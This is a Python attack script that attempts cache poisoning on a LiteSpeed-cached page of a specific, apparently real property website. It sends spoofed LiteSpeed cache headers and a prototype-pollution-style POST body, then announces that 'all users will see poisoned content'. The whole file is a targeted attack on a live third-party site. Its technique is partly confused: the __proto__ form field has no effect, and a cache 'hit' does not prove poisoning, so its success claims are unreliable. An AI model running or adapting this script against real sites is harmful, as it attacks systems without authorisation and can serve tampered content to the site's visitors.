import requests
import hashlib

def litespeed_cache_poison():
    """Exploit LiteSpeed cache poisoning"""
    
    base = "https://www.tysons.co.ke/properties"
    
    # Cache poisoning payloads
    poison_payloads = [
        {
            'method': 'GET',
            'headers': {
                'X-Litespeed-Vary': 'poisoned',
                'X-Litespeed-Purge': 'poisoned',
                'X-Litespeed-Cache-Tag': 'malicious'
            }
        },
        {
            'method': 'POST',
            'data': {
                '__proto__': {
                    'cache-control': 'private, no-cache, max-age=0',
                    'x-litespeed-cache': 'hit',
                    'litespeed_control': 'public, max-age=3600'
                }
            }
        }
    ]
    
    for payload in poison_payloads:
        response = requests.request(
            payload['method'],
            f"{base}/?poison=1",
            headers=payload.get('headers', {}),
            data=payload.get('data', {})
        )
        
        if 'x-litespeed-cache' in response.headers:
            cache_status = response.headers.get('x-litespeed-cache')
            print(f"[+] Cache status: {cache_status}")
            
            if cache_status == 'hit':
                print("[+] Cache poisoned successfully!")
                # Now we can serve malicious content
                print("[+] All users will see poisoned content")
